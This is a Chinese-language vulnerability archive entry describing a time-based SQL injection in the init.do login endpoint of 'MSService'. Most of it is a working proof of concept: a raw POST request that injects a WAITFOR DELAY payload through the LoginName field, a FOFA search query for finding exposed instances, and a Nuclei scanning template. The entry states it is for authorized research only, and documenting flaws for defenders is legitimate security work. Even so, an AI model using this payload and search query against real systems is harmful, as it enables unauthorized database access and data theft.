---
title: MSService服务init.do接口处存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: MSService
published: '2024-06-30'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7361.html
biupoc_url: https://poc.biu.life/ti/1c1AxUO0pr5h6QHttMWGoOoSomTmvbLp2HLKjLHfInxLAAOCbL-i-pD-4PM3Czy8QbCZlzfWrFsVwjJEs1digIHcQFi7RrnOJCEru3mvDg
references:
- https://www.ddpoc.com/DVB-2024-7361.html
---

# MSService服务init.do接口处存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1c1AxUO0pr5h6QHttMWGoOoSomTmvbLp2HLKjLHfInxLAAOCbL-i-pD-4PM3Czy8QbCZlzfWrFsVwjJEs1digIHcQFi7RrnOJCEru3mvDg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：MSService
- **收录日期**：2024-06-30
- **PoC 状态**：Public

## 描述

是微软开发的即时通讯和在线系统， 服务init.do接口处存在SQL注入漏洞。这可能导致泄露敏感数据、破坏数据库完整性，甚至获取对数据库的完全控制。

## PoC

```http
## MSService服务init.do接口处存在SQL注入漏洞



MSService 服务init.do接口处存在SQL注入漏洞。这可能导致泄露敏感数据、破坏数据库完整性，甚至获取对数据库的完全控制。



## fofa



```

title="MSService 服务"

```



## poc



```yaml

POST /init.do HTTP/1.1

Content-Length: 70

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64; rv:52.0) Gecko/20100101 Firefox/52.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3

Accept-Encoding: gzip, deflate

DNT: 1

Upgrade-Insecure-Requests: 1

Content-Type: application/json

Connection: close



{"LoginName":"1001' WAITFOR DELAY '0:0:3'-- znSL","password":"123456"}

```



![image-20240628170742181](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202406281707254.png)



### Nuclei POC



```yaml

id: MSService-init_do-SQL

info:

  name: MSService 服务init.do接口处存在SQL注入漏洞

  author: kingkong

  severity: high

  metadata:

    fofa-query: title="MSService 服务"



http:

  - raw:

      - |

        POST /init.do HTTP/1.1

        Host: {{Hostname}}

        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64; rv:52.0) Gecko/20100101 Firefox/52.0

        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8

        Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3

        Accept-Encoding: gzip, deflate

        DNT: 1

        Upgrade-Insecure-Requests: 1

        Content-Type: application/json

        Connection: close



        {"LoginName":"1001' WAITFOR DELAY '0:0:3'-- znSL","password":"123456"}



    matchers-condition: and

    matchers:

      - type: dsl

        dsl:

          - "duration>=3  && duration<=6 && status_code==200"

```
```

独立文件：[`pocs/2024/2024_msservice服务init-do接口处存在sql注入漏洞.http`](../../pocs/2024/2024_msservice服务init-do接口处存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7361.html
